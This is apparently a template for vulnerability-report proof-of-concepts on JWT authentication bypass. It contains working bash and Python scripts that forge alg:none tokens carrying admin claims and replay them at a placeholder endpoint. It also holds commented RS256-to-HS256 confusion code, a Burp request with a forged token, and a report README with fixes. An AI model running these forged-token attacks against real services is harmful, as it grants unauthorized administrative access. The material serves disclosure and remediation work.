---
type: auth_bypass
---

# Auth Bypass PoC Template

This template covers the most common forge path: **JWT `alg:none`**. For
RS256→HS256 confusion, OAuth `state` reuse, and SAML XSW, see the
"Variants" section below.

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
set -euo pipefail

TARGET="https://{TARGET_HOST}"
USER_TOKEN="{YOUR_USER_TOKEN}"   # legitimate token of an unprivileged user
ADMIN_PATH="{ENDPOINT}"

b64url() { python3 -c "import base64,sys;print(base64.urlsafe_b64encode(sys.stdin.buffer.read()).rstrip(b'=').decode())"; }

echo "=== Step 1: Baseline (legitimate user token) ==="
curl -sS -o /tmp/auth_user.json -w "status=%{http_code}\n" \
  -H "Authorization: Bearer ${USER_TOKEN}" \
  "${TARGET}${ADMIN_PATH}"

echo "=== Step 2: Forge alg:none token with admin claims ==="
HEADER=$(printf '{"alg":"none","typ":"JWT"}' | b64url)
PAYLOAD=$(printf '{"sub":"attacker","admin":true,"role":"superadmin"}' | b64url)
FORGED="${HEADER}.${PAYLOAD}."   # empty signature

echo "Forged token: ${FORGED}"

echo "=== Step 3: Replay forged token ==="
curl -sS -o /tmp/auth_forged.json -w "status=%{http_code}\n" \
  -H "Authorization: Bearer ${FORGED}" \
  "${TARGET}${ADMIN_PATH}"

echo "=== Step 4: Verify privileged response ==="
if jq -e '.admin == true or .role == "superadmin"' /tmp/auth_forged.json >/dev/null 2>&1; then
  echo "[VULNERABLE] Forged alg:none token granted admin access"
else
  echo "[NOT_VULNERABLE] Forged token rejected (status != 200 or no privileged fields)"
  exit 1
fi
```

## poc.py

```python
#!/usr/bin/env python3
"""{TITLE}
Generated: {TIMESTAMP}

JWT alg:none auth bypass on {ENDPOINT}.
Forges a token with admin claims and an empty signature.
"""
import base64
import json
import sys

import requests

TARGET = "https://{TARGET_HOST}"
ENDPOINT = "{ENDPOINT}"
USER_TOKEN = "{YOUR_USER_TOKEN}"


def b64url(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def forge_alg_none(claims: dict) -> str:
    header = b64url(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    payload = b64url(json.dumps(claims, separators=(",", ":")).encode())
    return f"{header}.{payload}."


def call(token: str) -> requests.Response:
    return requests.get(
        f"{TARGET}{ENDPOINT}",
        headers={"Authorization": f"Bearer {token}"},
        timeout=10,
    )


def looks_privileged(body: str) -> bool:
    try:
        j = json.loads(body)
    except Exception:
        return False
    return bool(
        j.get("admin") is True
        or j.get("role") in ("superadmin", "admin", "root")
        or "admin" in str(j).lower() and "true" in str(j).lower()
    )


def main() -> int:
    user = call(USER_TOKEN)
    print(f"[baseline]   user token   status={user.status_code}")

    for claims in (
        {"sub": "attacker", "admin": True},
        {"sub": "attacker", "role": "superadmin"},
        {"sub": "1", "permissions": ["admin"]},
    ):
        forged = forge_alg_none(claims)
        r = call(forged)
        ok = r.status_code == 200 and looks_privileged(r.text)
        marker = "VULN" if ok else "ok"
        print(f"[{marker}]  alg:none claims={claims}  status={r.status_code}")
        if ok:
            print("\n[VULNERABLE] alg:none accepted — forged admin token returns privileged data")
            print(f"Forged token: {forged}")
            return 0

    print("\n[NOT_VULNERABLE] alg:none rejected for all claim shapes; try RS256→HS256 variant")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

### Variants (uncomment in poc.py to test)

```python
# RS256 → HS256 confusion: sign forged token with public key as HMAC secret.
# Requires: pip install pyjwt cryptography
#
# import jwt
# pubkey_pem = open("server_public.pem", "rb").read()
# token = jwt.encode({"admin": True}, pubkey_pem, algorithm="HS256")
#
# OAuth state reuse: replay same `state` twice on /callback and check both succeed.
#
# SAML XSW: requires SAMLRaider or python3-saml; out of scope for the generic PoC.
```

## README.md

```markdown
# {TITLE}

**Type**: Authentication Bypass (JWT `alg:none`)
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}`
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The JWT verifier on `{ENDPOINT}` honors the `alg` field in the JWT header
and accepts `alg: none` with no signature. An attacker can forge a token
with arbitrary claims (e.g. `admin: true`) and obtain privileged access
without any credentials.

## Reproduction

### Prerequisites

- A test account on `{TARGET_HOST}` (only used to record the **baseline**
  unprivileged response — no admin account needed).
- `python3 + requests`.

### Steps

1. Replace `{YOUR_USER_TOKEN}` in `poc.py` with the unprivileged token.
2. Run `python3 poc.py`.
3. The script prints `[VULNERABLE]` and the forged token when the server
   accepts `alg: none` and returns privileged data.

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- Full administrative access without compromising any credential.
- Affects every endpoint protected by the same JWT verifier.
- Combined with admin-only endpoints (user impersonation, billing, audit
  log purge) leads to total tenant takeover.

## Suggested Fix

1. **Pin the algorithm**: explicitly pass `algorithms=["RS256"]` (or
   whichever is correct) to the JWT verifier; never trust the `alg` field
   from the header.
2. Reject tokens with `alg: none` regardless of library default.
3. For RS256, ensure the public key is loaded as a proper RSA key object
   (not raw bytes) — this also blocks RS256→HS256 confusion.
4. Add server-side authorization checks on top of token claims (don't
   trust `admin: true` from the JWT alone for high-impact actions).
5. Rotate signing keys; invalidate any tokens issued during the
   vulnerable window.
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>{METHOD}</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[{METHOD} {ENDPOINT} HTTP/1.1
Host: {TARGET_HOST}
Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhdHRhY2tlciIsImFkbWluIjp0cnVlfQ.

]]></request>
    <comment>Auth bypass — JWT alg:none, claims {"sub":"attacker","admin":true}</comment>
  </item>
</items>
```
